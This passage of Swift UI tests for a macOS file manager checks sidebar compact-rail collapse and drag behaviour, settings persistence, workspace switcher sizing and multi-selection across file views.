        #expect(controller.sidebarView.isCompactRail == true)
        #expect(controller.sidebarZoomButton.toolTip == "展开侧栏 (⌥⌘S)")

        controller.sidebarZoomButton.onClick?()
        controller.toolbarView.layoutSubtreeIfNeeded()
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(controller.sidebarView.frame.width >= DesignTokens.sidebarMinWidth)
        let backBtn = try #require(controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }.first { $0.symbolName == "chevron.left" })
        let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
        let expandedWsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
        #expect(backInWin.minX >= expandedWsInWin.maxX + 6)

        controller.sidebarZoomButton.onClick?()
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)
        #expect(controller.sidebarZoomButton.toolTip == "展开侧栏 (⌥⌘S)")

        // 3. 桌面 1240×780 下自动还原展开态（不覆盖桌面偏好）；先拖窄至 150pt（提示“最佳宽度”），点按自动缩放至最佳宽度（提示“收起侧栏”），再点按收起并持久化
        window.setContentSize(NSSize(width: 1240, height: 780))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(controller.sidebarZoomButton.toolTip == "收起侧栏 (⌥⌘S)")

        let optimalW = controller.sidebarView.preferredFullWidth()
        controller.mainSplitView.setPosition(150, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        #expect(controller.sidebarZoomButton.toolTip == "最佳宽度 (⌥⌘S)")

        controller.sidebarZoomButton.onClick?()
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)
        #expect(controller.sidebarZoomButton.toolTip == "收起侧栏 (⌥⌘S)")
        #expect(state.settings.sidebarCompactRail == false)

        controller.sidebarZoomButton.onClick?()
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)
        #expect(controller.sidebarZoomButton.toolTip == "展开侧栏 (⌥⌘S)")
        #expect(state.settings.sidebarCompactRail == true)

        // 4. 验证紧凑图标栏收起后图标完整落在 0...62pt 内，不会丢失
        func findFirstOutline(in root: NSView) -> NSOutlineView? {
            if let o = root as? NSOutlineView { return o }
            for sub in root.subviews {
                if let found = findFirstOutline(in: sub) { return found }
            }
            return nil
        }
        let outline = try #require(findFirstOutline(in: controller.sidebarView))
        var checkedIcons = 0
        for row in 0..<outline.numberOfRows {
            if let node = outline.item(atRow: row) as? SidebarNode,
                node.kind != .section,
                let cell = outline.view(atColumn: 0, row: row, makeIfNecessary: false) as? SidebarCellView,
                let icon = cell.subviews.compactMap({ $0 as? NSImageView }).first(where: { !$0.isHidden })
            {
                checkedIcons += 1
                #expect(icon.frame.width > 0)
                #expect(icon.frame.minX >= 0)
                #expect(icon.frame.maxX <= DesignTokens.sidebarCompactRailWidth)
            }
        }
        #expect(checkedIcons > 0)

        // 5. 验证 UserSettings / WorkspaceWindowLayout 持久化编解码与重建窗口恢复
        let encodedSettings = try JSONEncoder().encode(state.settings)
        let decodedSettings = try JSONDecoder().decode(UserSettings.self, from: encodedSettings)
        #expect(decodedSettings.sidebarCompactRail == true)

        let legacySettings = try JSONDecoder().decode(UserSettings.self, from: Data("{}".utf8))
        #expect(legacySettings.sidebarCompactRail == false)

        let capturedLayout = controller.captureCurrentWindowLayout()
        #expect(capturedLayout.sidebarCompactRail == true)
        let encodedLayout = try JSONEncoder().encode(capturedLayout)
        let decodedLayout = try JSONDecoder().decode(WorkspaceWindowLayout.self, from: encodedLayout)
        #expect(decodedLayout.sidebarCompactRail == true)

        let legacyLayout = try JSONDecoder().decode(WorkspaceWindowLayout.self, from: Data("{}".utf8))
        #expect(legacyLayout.sidebarCompactRail == false)

        let relaunched = MainWindowController()
        let relaunchedWindow = try #require(relaunched.window)
        relaunchedWindow.layoutIfNeeded()
        relaunched.layoutWindowSubtree()
        #expect(relaunched.sidebarView.isCompactRail == true)
        #expect(abs(relaunched.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)

        controller.toggleSidebar()
        #expect(controller.sidebarView.isHidden == true)
        #expect(controller.sidebarZoomButton.toolTip == "展开侧栏 (⌥⌘S)")
        controller.sidebarZoomButton.onClick?()
        #expect(controller.sidebarView.isHidden == false)
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)
    }

    @MainActor
    @Test("Sidebar pull-out from collapsed edge, drag spring-back to optimal width, and hidden relaunch persistence")
    func sidebarCollapsedEdgePullOutAndDragSpringBack() throws {
        let state = AppState.shared
        let origSettings = state.settings
        defer { state.updateSettings { $0 = origSettings } }

        state.updateSettings {
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
            $0.motionSpeed = .off
        }

        let controller = MainWindowController()
        controller.screenVisibleWidthOverrideForTesting = 1728
        let window = try #require(controller.window)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()

        let optimalW = controller.sidebarView.preferredFullWidth()
        #expect(optimalW >= DesignTokens.sidebarCompactRailSwitchThreshold)

        // 1. 拖到 0 折叠隐藏，状态同步且左边缘拉出热区仅覆盖工具栏下方区域
        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.setPosition(0, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.mainSplitView.onInteractiveDragDidEnd?(0)

        #expect(controller.sidebarView.isHidden == true)
        #expect(controller.mainSplitView.isSubviewCollapsed(controller.sidebarView) == true)
        #expect(state.settings.showSidebar == false)
        #expect(controller.sidebarZoomButton.toolTip == "展开侧栏 (⌥⌘S)")

        let dragRect = controller.mainSplitView.collapsedLeadingEdgeDragRect
        #expect(dragRect.width >= 12)
        #expect(dragRect.minY >= controller.toolbarView.frame.height - 1)

        // root (window.contentView) 非翻转坐标：底部/主体 y=200 命中 mainSplitView，顶部工具栏区域不命中
        let rootH = try #require(window.contentView).bounds.height
        #expect(controller.mainSplitView.hitTest(NSPoint(x: 10, y: 200)) === controller.mainSplitView)
        #expect(controller.mainSplitView.hitTest(NSPoint(x: 10, y: rootH - 16)) !== controller.mainSplitView)

        // 2. 从折叠边缘向右拖动但未过半阈值（x=20 < 31pt）仍保持隐藏
        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.applyCollapsedLeadingEdgeDrag(toX: 20)
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(controller.sidebarView.isHidden == true)
        #expect(state.settings.showSidebar == false)

        // 3. 从折叠边缘拖到紧凑轨区间（x=90）松手自动回弹到 62pt 紧凑图标栏
        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.applyCollapsedLeadingEdgeDrag(toX: 90)
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(controller.sidebarView.isHidden == false)
        #expect(controller.mainSplitView.isSubviewCollapsed(controller.sidebarView) == false)
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)
        #expect(state.settings.showSidebar == true)
        #expect(state.settings.sidebarCompactRail == true)

        // 4. 用按钮隐藏后，再从左边缘拖到展开区间（x=170）松手自动回弹到最佳宽度
        controller.toggleSidebar()
        #expect(controller.sidebarView.isHidden == true)
        #expect(state.settings.showSidebar == false)

        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.applyCollapsedLeadingEdgeDrag(toX: 170)
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(controller.sidebarView.isHidden == false)
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)
        #expect(state.settings.showSidebar == true)
        #expect(state.settings.sidebarCompactRail == false)

        // 5. 隐藏状态下双击左边缘热区也能展开至最佳宽度
        controller.toggleSidebar()
        #expect(controller.sidebarView.isHidden == true)
        controller.mainSplitView.onCollapsedLeadingEdgeDoubleClick?()
        #expect(controller.sidebarView.isHidden == false)
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)

        // 6. 交互拖宽（300pt）与拖窄（155pt / 95pt）松手自动回弹，非交互 setPosition(150) 不自动回弹
        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.setPosition(300, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)

        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.setPosition(155, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(abs(controller.sidebarView.frame.width - optimalW) <= 2)

        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.setPosition(95, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)

        controller.mainSplitView.setPosition(150, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        #expect(abs(controller.sidebarView.frame.width - 150) <= 2)

        // 7. 隐藏状态下重建窗口仍保持折叠隐藏
        controller.mainSplitView.onInteractiveDragDidBegin?(0)
        controller.mainSplitView.setPosition(0, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.mainSplitView.onInteractiveDragDidEnd?(0)
        #expect(state.settings.showSidebar == false)

        let relaunched = MainWindowController()
        let relaunchedWindow = try #require(relaunched.window)
        relaunchedWindow.layoutIfNeeded()
        relaunched.layoutWindowSubtree()
        #expect(relaunched.sidebarView.isHidden == true)
        #expect(relaunched.mainSplitView.isSubviewCollapsed(relaunched.sidebarView) == true)
    }

    @MainActor
    @Test("WorkspaceSwitcherButton adapts width like search box and shows full title without overlapping toolbar")
    func workspaceSwitcherAdaptiveWidthShowsFullTitle() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
            $0.motionSpeed = .off
        }

        let controller = MainWindowController()
        let window = try #require(controller.window)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()

        let backBtn = try #require(controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }.first { $0.symbolName == "chevron.left" })

        func checkNoToolbarOverlap() {
            controller.toolbarView.layoutSubtreeIfNeeded()
            let wsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
            let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
            #expect(backInWin.minX >= wsInWin.maxX + 6)
        }

        // 1. 默认「工作区」（未改动与已改动圆点态）完整显示，不被截断
        #expect(controller.workspaceSwitcher.workspaceTitle == "工作区")
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        controller.workspaceSwitcher.configure(
            title: "工作区", iconName: SavedWorkspace.defaultIconName, isNamedWorkspace: false, isModified: true, changeHint: "1 项变动")
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        // 2. 窄侧栏 180pt、紧凑图标栏 62pt、隐藏侧栏下依然完整显示「工作区」且与工具栏无重叠
        controller.mainSplitView.setPosition(DesignTokens.sidebarMinWidth, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        controller.mainSplitView.setPosition(DesignTokens.sidebarCompactRailWidth, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        controller.toggleSidebar()
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        // 恢复侧栏展开以便后续测试较长命名工作区
        controller.toggleSidebar()
        controller.mainSplitView.setPosition(224, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()

        // 3. 较长命名工作区在桌面 1240×780 下完整展开且与工具栏无重叠
        controller.workspaceSwitcher.configure(title: "前端设计工作空间", iconName: "sparkles", isNamedWorkspace: true, isModified: false, changeHint: nil)
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        #expect(controller.workspaceSwitcher.frame.width > 120)
        #expect(controller.workspaceSwitcher.frame.width <= 240)
        checkNoToolbarOverlap()

        // 4. 小屏 720×450 下自适应收缩上限，默认「工作区」仍完整显示且无重叠
        window.setContentSize(NSSize(width: 720, height: 450))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.frame.width <= 156)
        checkNoToolbarOverlap()

        controller.workspaceSwitcher.configure(
            title: "工作区", iconName: SavedWorkspace.defaultIconName, isNamedWorkspace: false, isModified: false, changeHint: nil)
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.isTitleFullyVisible == true)
        checkNoToolbarOverlap()

        // 5. 超长工作区名称在桌面与小屏下分别受自适应上限约束，且不挤压工具栏按钮
        let veryLongName = String(repeating: "超长工作区名称", count: 4)
        controller.workspaceSwitcher.configure(title: veryLongName, iconName: "folder.fill", isNamedWorkspace: true, isModified: true, changeHint: "已变动")
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.frame.width <= 156)
        checkNoToolbarOverlap()

        window.setContentSize(NSSize(width: 1240, height: 780))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        #expect(controller.workspaceSwitcher.frame.width <= 240)
        checkNoToolbarOverlap()
    }

    @MainActor
    @Test("Compact pure-icon sidebar hides empty sections and group text, keeps divider lines, and auto-expands collapsed sections on hover")
    func compactRailSectionGroupingIndicatorsAndActions() throws {
        func findFirst<T: NSView>(ofType type: T.Type, in root: NSView) -> T? {
            if let match = root as? T { return match }
            for sub in root.subviews {
                if let found = findFirst(ofType: type, in: sub) { return found }
            }
            return nil
        }

        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: DesignTokens.sidebarCompactRailWidth, height: 520))
        let fav1 = SidebarNode(id: "loc-home", kind: .location, title: "主目录", iconName: "house.fill", path: "/tmp")
        let fav2 = SidebarNode(id: "loc-docs", kind: .location, title: "文稿", iconName: "doc.fill", path: "/var")
        let secFav = SidebarNode(id: "sec-fav", kind: .section, title: "个人收藏", children: [fav1, fav2])

        let ai1 = SidebarNode(id: "ai-workbench", kind: .location, title: "智能整理", iconName: "wand.and.stars", path: "/tmp")
        let secAI = SidebarNode(id: "sec-ai", kind: .section, title: "AI 工作台", children: [ai1])

        let secWs = SidebarNode(id: "sec-ws", kind: .section, title: "工作区", children: [])

        let tag1 = SidebarNode(id: "tag-red", kind: .tag, title: "红色", iconName: "circle.fill", tagColor: .systemRed)
        let tag2 = SidebarNode(id: "tag-blue", kind: .tag, title: "蓝色", iconName: "circle.fill", tagColor: .systemBlue)
        let tag3 = SidebarNode(id: "tag-green", kind: .tag, title: "绿色", iconName: "circle.fill", tagColor: .systemGreen)
        let secTag = SidebarNode(id: "sec-tag", kind: .section, title: "标签", children: [tag1, tag2, tag3])

        let secCloud = SidebarNode(id: "sec-cloud", kind: .section, title: "云端存储", children: [])

        sidebar.setCompactRail(true)
        sidebar.setNodes([secFav, secAI, secWs, secTag, secCloud])
        sidebar.layoutSubtreeIfNeeded()

        let outline = try #require(findFirst(ofType: NSOutlineView.self, in: sidebar))
        let rowSpacing = outline.intercellSpacing.height

        // 1. 空分组在紧凑栏不显示，放大展开为完整侧栏后重新显示
        #expect(outline.row(forItem: secWs) == -1)
        #expect(outline.row(forItem: secCloud) == -1)

        sidebar.setCompactRail(false)
        sidebar.layoutSubtreeIfNeeded()
        #expect(outline.row(forItem: secWs) >= 0)
        #expect(outline.row(forItem: secCloud) >= 0)

        sidebar.setCompactRail(true)
        sidebar.layoutSubtreeIfNeeded()
        #expect(outline.row(forItem: secWs) == -1)
        #expect(outline.row(forItem: secCloud) == -1)

        // 2. 所有分组行均不显示文字标题或折叠箭头
        for section in [secFav, secAI, secTag] {
            let row = outline.row(forItem: section)
            #expect(row >= 0)
            let cell = try #require(outline.view(atColumn: 0, row: row, makeIfNecessary: true) as? SidebarCellView)
            cell.layoutSubtreeIfNeeded()
            let visibleTexts = cell.subviews.compactMap { $0 as? NSTextField }.filter { !$0.isHidden }
            #expect(visibleTexts.isEmpty)
        }

        // 3. 已展开分组退化为纯分割线占位，没有任何可见子视图
        let favRow = outline.row(forItem: secFav)
        let fav1Row = outline.row(forItem: fav1)
        let aiRow = outline.row(forItem: secAI)
        let tagRow = outline.row(forItem: secTag)
        #expect(favRow >= 0 && fav1Row >= 0 && aiRow >= 0 && tagRow >= 0)
        #expect(outline.rect(ofRow: favRow).height == 1 + rowSpacing)
        #expect(outline.rect(ofRow: fav1Row).height == 28 + rowSpacing)
        #expect(outline.rect(ofRow: aiRow).height == 13 + rowSpacing)

        let favRV = try #require(outline.rowView(atRow: favRow, makeIfNecessary: true) as? SidebarRowView)
        #expect(favRV.isSectionRow == true)
        #expect(favRV.isFirstSectionRow == true)
        #expect(favRV.isSectionExpanded == true)

        let favCell = try #require(outline.view(atColumn: 0, row: favRow, makeIfNecessary: true) as? SidebarCellView)
        favCell.layoutSubtreeIfNeeded()
        #expect(favCell.subviews.allSatisfy { $0.isHidden })
        #expect(favCell.compactSectionTooltip == nil)

        let aiCell = try #require(outline.view(atColumn: 0, row: aiRow, makeIfNecessary: true) as? SidebarCellView)
        aiCell.layoutSubtreeIfNeeded()
        #expect(aiCell.subviews.allSatisfy { $0.isHidden })
        #expect(aiCell.compactSectionTooltip == nil)

        // 4. 折叠分组（sec-tag 默认收起）仅显示 1 个图标（无文字），子项隐藏
        let tagRV = try #require(outline.rowView(atRow: tagRow, makeIfNecessary: true) as? SidebarRowView)
        #expect(tagRV.isSectionRow == true)
        #expect(tagRV.isFirstSectionRow == false)
        #expect(tagRV.isSectionExpanded == false)
        #expect(tagRV.hasSectionChildren == true)
        #expect(outline.rect(ofRow: tagRow).height == 41 + rowSpacing)
        #expect(outline.row(forItem: tag1) == -1)

        let tagCell = try #require(outline.view(atColumn: 0, row: tagRow, makeIfNecessary: true) as? SidebarCellView)
        tagCell.layoutSubtreeIfNeeded()
        let tagVisibleIcons = tagCell.subviews.compactMap { $0 as? NSImageView }.filter { !$0.isHidden }
        #expect(tagVisibleIcons.count == 1)
        let tagIcon = try #require(tagVisibleIcons.first)
        #expect(tagIcon.frame.minX >= 0 && tagIcon.frame.maxX <= DesignTokens.sidebarCompactRailWidth)
        #expect(tagIcon.frame.maxY <= 28)
        #expect(
            tagCell.compactSectionTooltip
                == String(
                    format: GotooL10n.text("sidebar.section.compactTooltip", defaultValue: "%@ · %lld items"),
                    secTag.title,
                    Int64(3)
                )
        )

        // 5. 悬浮到折叠分组后自动展开其子项，且分组行转为分割线
        sidebar.handleCompactHoverRow(tagRow, immediate: true)
        sidebar.layoutSubtreeIfNeeded()
        #expect(sidebar.activeHoverExpandedSectionID == "sec-tag")
        #expect(outline.isItemExpanded(secTag) == true)
        let expandedTagRow = outline.row(forItem: secTag)
        #expect(expandedTagRow >= 0)
        #expect(outline.rect(ofRow: expandedTagRow).height == 13 + rowSpacing)
        let expandedTagCell = try #require(outline.view(atColumn: 0, row: expandedTagRow, makeIfNecessary: true) as? SidebarCellView)
        #expect(expandedTagCell.subviews.allSatisfy { $0.isHidden })

        for tagChild in [tag1, tag2, tag3] {
            let childRow = outline.row(forItem: tagChild)
            #expect(childRow >= 0)
            let childCell = try #require(outline.view(atColumn: 0, row: childRow, makeIfNecessary: true) as? SidebarCellView)
            childCell.layoutSubtreeIfNeeded()
            let childIcon = try #require(childCell.subviews.compactMap { $0 as? NSImageView }.first { !$0.isHidden })
            #expect(childIcon.frame.minX >= 0 && childIcon.frame.maxX <= DesignTokens.sidebarCompactRailWidth)
        }

        // 6. 鼠标停留在展开的子标签上时保持展开
        let tag2Row = outline.row(forItem: tag2)
        sidebar.handleCompactHoverRow(tag2Row, immediate: true)
        sidebar.layoutSubtreeIfNeeded()
        #expect(sidebar.activeHoverExpandedSectionID == "sec-tag")
        #expect(outline.isItemExpanded(secTag) == true)

        // 7. 移到其他分组或移出后自动收拢为 1 个图标，且不覆盖默认折叠记忆
        sidebar.handleCompactHoverRow(fav1Row, immediate: true)
        sidebar.layoutSubtreeIfNeeded()
        #expect(sidebar.activeHoverExpandedSectionID == nil)
        #expect(outline.isItemExpanded(secTag) == false)
        #expect(outline.row(forItem: tag1) == -1)
        let recollapsedTagRow = outline.row(forItem: secTag)
        #expect(outline.rect(ofRow: recollapsedTagRow).height == 41 + rowSpacing)

        sidebar.handleCompactHoverRow(recollapsedTagRow, immediate: true)
        #expect(outline.isItemExpanded(secTag) == true)
        sidebar.handleCompactHoverExited(immediate: true)
        sidebar.layoutSubtreeIfNeeded()
        #expect(sidebar.activeHoverExpandedSectionID == nil)
        #expect(outline.isItemExpanded(secTag) == false)

        // 切换回宽栏再切回紧凑栏，sec-tag 仍保持默认收起态
        sidebar.setCompactRail(false)
        sidebar.setCompactRail(true)
        #expect(outline.isItemExpanded(secTag) == false)
    }

    @MainActor
    @Test("FileListView, FileColumnsView, FileIconsView, and FileGalleryView support Shift/Command/marquee batch multi-selection")
    func fileViewsBatchMultiSelectionShiftCommandAndMarquee() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let subDir = dir.appendingPathComponent("AlphaDir", isDirectory: true)
        try FileManager.default.createDirectory(at: subDir, withIntermediateDirectories: true)
        let f1 = dir.appendingPathComponent("b.txt")
        let f2 = dir.appendingPathComponent("c.txt")
        let f3 = dir.appendingPathComponent("d.md")
        let f4 = dir.appendingPathComponent("e.md")
        for u in [f1, f2, f3, f4] {
            try "hi".write(to: u, atomically: true, encoding: .utf8)
        }
        let entries = FileService.loadEntries(at: dir, showHidden: false, sortKey: .name, ascending: true, folderPlacement: .top)
        #expect(entries.count == 5)

        // 1. FileListView：Shift / Command / 橡皮筋框选 / 分组跳过表头
        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        listView.currentDirectory = dir
        listView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        listView.layoutSubtreeIfNeeded()
        let listTable = try #require(listView.subviews.compactMap { $0 as? NSScrollView }.first?.documentView as? NSTableView)
        #expect(listTable.allowsMultipleSelection == true)

        // 分组模式下第 0 行为表头（不可选），第 1 行为 AlphaDir，第 2 行为 d.md 表头... 找到前几个真实数据行索引
        var entryRows: [Int] = []
        for r in 0..<listTable.numberOfRows {
            if listView.tableView(listTable, shouldSelectRow: r) {
                entryRows.append(r)
            }
        }
        #expect(entryRows.count == 5)

        listView.simulateClickSelection(row: entryRows[0], modifiers: [])
        #expect(listView.selectedEntries.count == 1)
        listView.simulateClickSelection(row: entryRows[3], modifiers: .shift)
        #expect(listView.selectedEntries.count == 4)
        listView.simulateClickSelection(row: entryRows[1], modifiers: .command)
        #expect(listView.selectedEntries.count == 3)
        listView.simulateClickSelection(row: entryRows[4], modifiers: .command)
        #expect(listView.selectedEntries.count == 4)

        let r1 = listTable.rect(ofRow: entryRows[1])
        let r3 = listTable.rect(ofRow: entryRows[3])
        listView.simulateMarqueeSelection(
            from: NSPoint(x: 320, y: r1.midY),
            to: NSPoint(x: 360, y: r3.midY),
            modifiers: []
        )
        #expect(listView.selectedEntries.count == 3)
        let r4 = listTable.rect(ofRow: entryRows[4])
        listView.simulateMarqueeSelection(
            from: NSPoint(x: 320, y: r4.minY + 2),
            to: NSPoint(x: 360, y: r4.maxY - 2),
            modifiers: .shift
        )
        #expect(listView.selectedEntries.count == 4)
        let r2 = listTable.rect(ofRow: entryRows[2])
        listView.simulateMarqueeSelection(
            from: NSPoint(x: 320, y: r2.minY + 2),
            to: NSPoint(x: 360, y: r2.maxY - 2),
            modifiers: .command
        )
        #expect(listView.selectedEntries.count == 3)

        listView.simulateClickSelection(row: -1, modifiers: [])
        #expect(listView.selectedEntries.isEmpty)

        // 2. FileColumnsView：开启多选 + Shift/Command/框选 + 批量全选/反选 + 仅单选目录时展开子列
        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 720, height: 340))
        colView.currentDirectory = dir
        var colCallbackCount = 0
        colView.onSelectionChanged = { sel in colCallbackCount = sel.count }
        colView.setEntries(entries, sortKey: .name, ascending: true)
        colView.layoutSubtreeIfNeeded()

        let colScroll = try #require(colView.subviews.compactMap { $0 as? NSScrollView }.first)
        let colContainer = try #require(colScroll.documentView)
        let col0View = try #require(colContainer.subviews.first)
        let col0Table = try #require(col0View.subviews.compactMap { $0 as? NSScrollView }.first?.documentView as? NSTableView)
        #expect(col0Table.allowsMultipleSelection == true)

        colView.selectURLs([subDir])
        await colView.waitForPendingColumnLoads()
        #expect(colView.selectedEntries.count == 1)
        #expect(colCallbackCount == 1)
        #expect(colView.columnSelectionCounts == [1, 0])

        colView.simulateClickSelection(inColumn: 0, row: 0, modifiers: [])
        #expect(colView.selectedEntries.count == 1)
        #expect(colCallbackCount == 1)

        colView.simulateClickSelection(inColumn: 0, row: 3, modifiers: .shift)
        #expect(colView.selectedEntries.count == 4)
        #expect(colCallbackCount == 4)
        #expect(colView.columnSelectionCounts == [4])

        colView.simulateClickSelection(inColumn: 0, row: 1, modifiers: .command)
        #expect(colView.selectedEntries.count == 3)
        #expect(colCallbackCount == 3)

        let cr1 = col0Table.rect(ofRow: 1)
        let cr3 = col0Table.rect(ofRow: 3)
        colView.simulateMarqueeSelection(
            inColumn: 0,
            from: NSPoint(x: 180, y: cr1.midY),
            to: NSPoint(x: 210, y: cr3.midY),
            modifiers: []
        )
        #expect(colView.selectedEntries.count == 3)

        colView.selectAllEntries()
        #expect(colView.selectedEntries.count == 5)
        colView.invertSelection()
        #expect(colView.selectedEntries.isEmpty)
        colView.selectURLs([f1, f3])
        #expect(colView.selectedEntries.count == 2)
        colView.deselectAllEntries()
        #expect(colView.selectedEntries.isEmpty)

        // 3. FileIconsView：多选更新 FileIconGridItem.isSelected 与卡片选中态
        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        iconsView.setEntries(entries, sortKey: .name, ascending: true)
        iconsView.layoutSubtreeIfNeeded()
        let iconsCollection = try #require(iconsView.subviews.compactMap { $0 as? NSScrollView }.first?.documentView as? NSCollectionView)
        #expect(iconsCollection.allowsMultipleSelection == true)
        iconsView.selectURLs([f1, f2, f3])
        #expect(iconsView.selectedEntries.count == 3)
        let iconItem1 = try #require(iconsCollection.item(at: IndexPath(item: 1, section: 0)) as? FileIconGridItem)
        #expect(iconItem1.isSelected == true)
        iconsView.invertSelection()
        #expect(iconsView.selectedEntries.count == 2)

        // 4. FileGalleryView：开启多选与可空选，支持 selectURLs / 全选 / 反选 / 清空
        let galleryView = FileGalleryView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        var galleryCallbackCount = 0
        galleryView.onSelectionChanged = { sel in galleryCallbackCount = sel.count }
        galleryView.setEntries(entries)
        galleryView.layoutSubtreeIfNeeded()
        let stripCollection = try #require(galleryView.subviews.compactMap { $0 as? NSScrollView }.first?.documentView as? NSCollectionView)
        #expect(stripCollection.allowsMultipleSelection == true)
        #expect(stripCollection.allowsEmptySelection == true)
        galleryView.selectURLs([f1, f4])
        #expect(galleryView.selectedEntries.count == 2)
        #expect(galleryCallbackCount == 2)
        galleryView.selectAllEntries()
        #expect(galleryView.selectedEntries.count == 5)
        galleryView.invertSelection()
        #expect(galleryView.selectedEntries.isEmpty)
        galleryView.selectURLs([f2, f3])
        #expect(galleryView.selectedEntries.count == 2)
        galleryView.deselectAllEntries()
        #expect(galleryView.selectedEntries.isEmpty)
    }

    @MainActor
    @Test("Wave 1 UI regressions: small byte formatting, PathBar right-edge clamping, brief visibility, and StashShelf narrow layout")
    func wave1UIPolishRegressions() {
        let smallFile = FileEntry(
            url: URL(fileURLWithPath: "/tmp/small.txt"),
            name: "small.txt",
            isDirectory: false,
            fileSize: 679
        )
        let zeroFile = FileEntry(
            url: URL(fileURLWithPath: "/tmp/empty.txt"),
            name: "empty.txt",
            isDirectory: false,
            fileSize: 0
        )
        let dirEntry = FileEntry(
            url: URL(fileURLWithPath: "/tmp/folder"),
            name: "folder",
            isDirectory: true,
            fileSize: 4096
        )
        #expect(smallFile.formattedSize == "679 B")
        #expect(zeroFile.formattedSize == "0 B")
        #expect(dirEntry.formattedSize == "—")

        let pathBar = PathBarView(frame: NSRect(x: 0, y: 0, width: 180, height: 28))
        pathBar.setURL(URL(fileURLWithPath: "/Users/tester/AI/Projects/Archive/Subfolder/Gotoo"))
